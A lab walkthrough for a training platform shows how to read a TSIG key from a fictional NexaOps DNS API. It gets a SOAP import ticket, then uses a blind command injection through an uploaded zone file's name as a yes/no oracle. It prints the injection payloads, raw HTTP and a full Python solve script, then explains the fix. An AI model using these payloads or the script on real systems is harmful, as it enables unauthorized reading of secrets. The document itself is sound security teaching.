# Walkthrough — Automation API: a zone import behind a legacy ticket

**Account:** `marcus.chen` (Operator) · **APIs:** REST `http://127.0.0.1:8480/api/v2` and SOAP
`http://127.0.0.1:8480/soap/ZoneTickets?wsdl` · **Worker:** `zone-api-01` (Alpine, `/bin/sh` = BusyBox ash) ·
**Level:** Insane

## The chain

| Step | What | API |
|---|---|---|
| 1 | Find the way in: an import without a ticket answers `428` and names the legacy ZoneTickets service | REST |
| 2 | Read its WSDL and call `IssueImportTicket` for the zone | SOAP (another API) |
| 3 | Upload zone files with the ticket: the uploaded file's **name** reaches a shell, and `valid` is its exit status | REST (the key step) |
| 4 | Turn `valid` into a yes/no question about one character of `conf/tsig.key`; script 48 questions | REST |
| 5 | Prove the key with `POST /api/v2/dns/zones/{zone}/tsig/verify` | REST |

Techniques: **blind** injection (a boolean oracle) and **file-based** injection (a file name in a command line).

## 1. Get a key and look at the DNS routes

1. Sign in to NexaOps as `marcus.chen`, open **Developers** (or **My account**) and copy your API key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   H="Authorization: Bearer $NEXAOPS_API_KEY"
   curl -s -H "$H" "$NX/api/v2/dns/zones"
   ```

   Three zones: `nexaops.internal`, `fra1.nexaops.internal`, `lon.nexaops.internal`. The OpenAPI document
   (`/api/openapi.json`, tag **DNS**) also lists `POST /api/v2/dns/zones/{zone}/imports` (multipart field
   `zonefile`, header `X-Zone-Ticket`) and `POST /api/v2/dns/zones/{zone}/tsig/verify`, which "checks a TSIG key
   (12 hexadecimal characters) against the zone service's transfer key (`conf/tsig.key` on the service)" and never
   returns it. That is the objective: the key in `conf/tsig.key`.

## 2. The way in: 428 Precondition Required

2. Try an import. Save a zone file as `fra1.zone`:

   ```text
   $ORIGIN fra1.nexaops.internal.
   $TTL 3600
   @ IN SOA ns1.nexaops.internal. hostmaster.nexaops.internal. 2026120301 3600 600 604800 300
   @ IN NS ns1.nexaops.internal.
   app-02 IN A 172.30.40.34
   ```

   ```bash
   curl -s -H "$H" -F "zonefile=@fra1.zone" "$NX/api/v2/dns/zones/fra1.nexaops.internal/imports"
   # 428 {"error":{"code":"ticket_required","message":"Zone imports need an X-Zone-Ticket from the legacy
   #      ZoneTickets service (/soap/ZoneTickets)."}}
   ```

   The OpenAPI document does not say where tickets come from — the error does.

## 3. A ticket from the legacy SOAP service

3. ```bash
   curl -s "$NX/soap/ZoneTickets?wsdl"
   ```

   One operation in the namespace `urn:nexaops:dns:zonetickets:v1`: `IssueImportTicket(zone)`, SOAP 1.1, with a
   WS-Security UsernameToken (user name + API key). Save as `ticket.xml`:

   ```xml
   <s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:dns:zonetickets:v1"
       xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
     <s:Header><wsse:Security><wsse:UsernameToken>
       <wsse:Username>marcus.chen</wsse:Username><wsse:Password>nxo_live_...</wsse:Password>
     </wsse:UsernameToken></wsse:Security></s:Header>
     <s:Body><t:IssueImportTicket><zone>fra1.nexaops.internal</zone></t:IssueImportTicket></s:Body>
   </s:Envelope>
   ```

   ```bash
   curl -s "$NX/soap/ZoneTickets" -H 'Content-Type: text/xml; charset=utf-8' \
     -H 'SOAPAction: "urn:nexaops:dns:zonetickets:v1/IssueImportTicket"' --data-binary @ticket.xml
   # ...<ticket>ZT-3f1c9a0b5d2e7c41</ticket><zone>fra1.nexaops.internal</zone><expiresAt>...</expiresAt>...
   export TICKET=ZT-3f1c9a0b5d2e7c41
   ```

   A ticket is valid for one zone for 15 minutes and can be used for several imports.

4. With the ticket the import works — and says almost nothing:

   ```bash
   curl -s -H "$H" -H "X-Zone-Ticket: $TICKET" -F "zonefile=@fra1.zone" "$NX/api/v2/dns/zones/fra1.nexaops.internal/imports"
   # {"fileName":"fra1.zone","records":3,"valid":true,"zone":"fra1.nexaops.internal"}
   ```

   A broken file gives `{"valid":false}` and nothing else: no output, no error text.

## 4. Find what reaches the shell

5. The reply repeats `fileName`: the name the client gave the upload, not a documented parameter. The zone
   service keeps it. curl lets you choose it with `;filename=`:

   ```bash
   curl -s -H "$H" -H "X-Zone-Ticket: $TICKET" -F 'zonefile=@fra1.zone;filename=a"b.zone' \
     "$NX/api/v2/dns/zones/fra1.nexaops.internal/imports"
   # {"fileName":"a\"b.zone","valid":false,...}
   ```

   The same, valid, file is now *invalid*: a double quote in the name broke the command that checks it. The name
   sits between double quotes in a shell command line, roughly `zonecheck <zone> "imports/<name>"`, and `valid` is
   that command line's exit status. The only rules on the name: it ends with `.zone`, has no `/` and is at most
   120 characters.

6. Make the name decide the answer. After the quote, a `;` starts a new command; the last command's exit status is
   the answer; a `#` turns the rest (including the closing quote) into a comment:

   ```text
   x.zone";exit 0;#.zone      →  valid: true
   x.zone";exit 1;#.zone      →  valid: false
   ```

   (curl encodes the quote in the file name as `%22`; NexaOps decodes it back.)

## 5. One bit at a time

7. The worker is BusyBox: no bash, but `case`, `cut` and command substitution work. `/` is not allowed in the name,
   so change into `conf` first. This name asks "is the first character of `conf/tsig.key` one of 0–7?":

   ```text
   x.zone";case $(cd conf&&cut -c1 tsig.key) in [01234567]) exit 0;; *) exit 1;; esac;#.zone
   ```

   `valid: true` means yes. Halving the candidates `0123456789abcdef` four times finds one character; 12 characters
   take 48 requests (a few seconds). Check the oracle first with an always-true set (`[0123456789abcdef]`) and an
   always-false one (`[xyz]`).

## 6. Prove it

8. ```bash
   curl -s -H "$H" -H 'Content-Type: application/json' -d '{"key":"<the 12 characters>"}' \
     "$NX/api/v2/dns/zones/fra1.nexaops.internal/tsig/verify"
   # {"valid":true,"zone":"fra1.nexaops.internal"}
   ```

One oracle request as raw HTTP:

```http
POST /api/v2/dns/zones/fra1.nexaops.internal/imports HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
X-Zone-Ticket: ZT-3f1c9a0b5d2e7c41
Content-Type: multipart/form-data; boundary=b0undary

--b0undary
Content-Disposition: form-data; name="zonefile"; filename="x.zone%22;case $(cd conf&&cut -c1 tsig.key) in [01234567]) exit 0;; *) exit 1;; esac;#.zone"
Content-Type: text/plain

$ORIGIN fra1.nexaops.internal.
...
--b0undary--
```

## How completion is detected

The key is rotated on every reset and no operation ever returns it. The worker marks the lab solved when
`tsig/verify` (`tsig.verify` on `zone-api-01`) is called with the right key in vulnerable mode: giving it proves it
was read through the import answers.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure** (this resets the key).
2. A normal import with a ticket still answers `valid: true` for a good zone file.
3. Every oracle name gets `400`: *The zone file name may only contain letters, digits, dots, dashes and underscores
   and end with .zone.* The solution script stops at its first question.

## Why the fix works

```python
if not SAFE_NAME_RE.fullmatch(name):                       # [A-Za-z0-9][A-Za-z0-9._-]{0,99}\.zone
    raise UserError(SAFE_NAME_RULE)
stored = f"imports/import-{count}.zone"                    # a generated name: the client's name is only data
res = ctx.run(["sh", "scripts/zonecheck.sh", zone, stored])   # an argument vector, no command line
```

The answer is the zone check's own exit status again. Hiding output never made the injection harmless: one bit per
request is enough to read any file the worker can read.

## Solution script

`solve.py` in this lab's folder runs the whole chain with the Python standard library: the 428, the SOAP ticket, the
oracle check, 48 questions and the TSIG check.

```bash
python3 solve.py --url http://127.0.0.1:8480
```

```python
#!/usr/bin/env python3
"""Lab 45 solution: read zone-api-01's TSIG key through zone imports, one valid/invalid answer at a time.

    python3 solve.py [--url http://127.0.0.1:8480]

The chain: the Automation API's zone import answers 428 and names the legacy ZoneTickets SOAP service; its WSDL
issues an import ticket; with the ticket, the uploaded zone file's *name* reaches a BusyBox ash command line whose
exit status is the only answer (valid true/false). A `case` on one character of conf/tsig.key turns that answer
into a yes/no question; 12 characters x 4 questions read the key, and the TSIG check proves it.
Python standard library only.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import uuid
from xml.sax.saxutils import escape

ZONE = "fra1.nexaops.internal"
HEX = "0123456789abcdef"
ZONE_FILE = (f"$ORIGIN {ZONE}.\n$TTL 3600\n@ IN SOA ns1.nexaops.internal. hostmaster.nexaops.internal. "
             "2026120301 3600 600 604800 300\n@ IN NS ns1.nexaops.internal.\napp-02 IN A 172.30.40.34\n").encode()
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def sign_in(base, username, password):
    """A browser session: the login form (with its CSRF token), then the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"', page) or re.search(r'value="([^"]+)"\s+name="csrf_token"', page)
    if not token:
        fail(f"no sign-in form at {base}/login")
    form = urllib.parse.urlencode({"username": username, "password": password, "csrf_token": token.group(1)}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    account = opener.open(f"{base}/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        fail(f"could not sign in as {username}")
    return key.group(1)


def send(method, url, body=None, headers=None):
    req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return response.status, response.read().decode()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode()


class ZoneImport:
    def __init__(self, base, key):
        self.base, self.key, self.ticket = base, key, ""

    def upload(self, name, data=ZONE_FILE):
        boundary = uuid.uuid4().hex
        quoted = name.replace('"', "%22")          # as browsers, curl and requests encode a quote in a file name
        body = (f'--{boundary}\r\nContent-Disposition: form-data; name="zonefile"; filename="{quoted}"\r\n'
                f"Content-Type: text/plain\r\n\r\n").encode() + data + f"\r\n--{boundary}--\r\n".encode()
        headers = {"Authorization": f"Bearer {self.key}", "Content-Type": f"multipart/form-data; boundary={boundary}"}
        if self.ticket:
            headers["X-Zone-Ticket"] = self.ticket
        status, text = send("POST", f"{self.base}/api/v2/dns/zones/{ZONE}/imports", body, headers)
        return status, json.loads(text or "{}")

    def ask(self, position, chars):
        """Is character `position` of conf/tsig.key one of `chars`? The exit status of the case is the answer."""
        name = f'x.zone";case $(cd conf&&cut -c{position} tsig.key) in [{chars}]) exit 0;; *) exit 1;; esac;#.zone'
        status, result = self.upload(name)
        if status != 200:
            fail(f"the import refused the file name ({status}): {result.get('error', {}).get('message', result)}")
        return result["valid"]


def issue_ticket(base, key):
    status, wsdl = send("GET", f"{base}/soap/ZoneTickets?wsdl")
    namespace = re.search(r'targetNamespace="([^"]+)"', wsdl) if status == 200 else None
    if not namespace or "IssueImportTicket" not in wsdl:
        fail("no ZoneTickets WSDL")
    ns = namespace.group(1)
    envelope = (f'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="{ns}"><s:Header>'
                f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>'
                f"<wsse:Password>{escape(key)}</wsse:Password></wsse:UsernameToken></wsse:Security></s:Header>"
                f"<s:Body><t:IssueImportTicket><zone>{ZONE}</zone></t:IssueImportTicket></s:Body></s:Envelope>")
    status, text = send("POST", f"{base}/soap/ZoneTickets", envelope.encode(),
                        {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{ns}/IssueImportTicket"'})
    ticket = re.search(r"<ticket>([^<]+)</ticket>", text)
    if status != 200 or not ticket:
        fail(f"IssueImportTicket failed ({status})")
    return ticket.group(1)


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL (default %(default)s)")
    base = parser.parse_args().url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    print("[+] signed in as marcus.chen, API key from My account")
    zones = ZoneImport(base, key)

    # 1. The way in: an import without a ticket names the service that issues them.
    status, refused = zones.upload("fra1-2026-12-03.zone")
    if status != 428:
        fail(f"expected 428 Precondition Required, got {status}")
    print(f"[+] 428: {refused['error']['message']}")

    # 2. The legacy SOAP service issues the ticket (valid 15 minutes for this zone).
    zones.ticket = issue_ticket(base, key)
    print(f"[+] IssueImportTicket({ZONE}) -> {zones.ticket}")

    # 3. A normal import works, and the answer is only valid/invalid.
    status, normal = zones.upload("fra1-2026-12-03.zone")
    if status != 200 or normal.get("valid") is not True:
        fail(f"a normal zone import failed ({status}): {normal}")
    if not zones.ask(1, HEX) or zones.ask(1, "xyz"):
        fail("the file name does not decide the answer (always-true / always-false questions)")
    print("[+] the file name decides the answer: valid = yes, invalid = no")

    # 4. Read the 12 hexadecimal characters of conf/tsig.key, halving the candidates each time.
    secret = ""
    for position in range(1, 13):
        candidates = HEX
        while len(candidates) > 1:
            half = candidates[: len(candidates) // 2]
            candidates = half if zones.ask(position, half) else candidates[len(half):]
        secret += candidates
        print(f"    tsig.key[{position:2d}] = {candidates}   ({secret})")

    # 5. Prove it with the Automation API's TSIG check.
    status, text = send("POST", f"{base}/api/v2/dns/zones/{ZONE}/tsig/verify", json.dumps({"key": secret}).encode(),
                        {"Authorization": f"Bearer {key}", "Content-Type": "application/json"})
    if status != 200 or not json.loads(text).get("valid"):
        fail(f"the TSIG check did not accept {secret} ({status}): {text}")
    print(f"[+] TSIG key of zone-api-01: {secret} (accepted by POST /api/v2/dns/zones/{ZONE}/tsig/verify)")


if __name__ == "__main__":
    main()
```
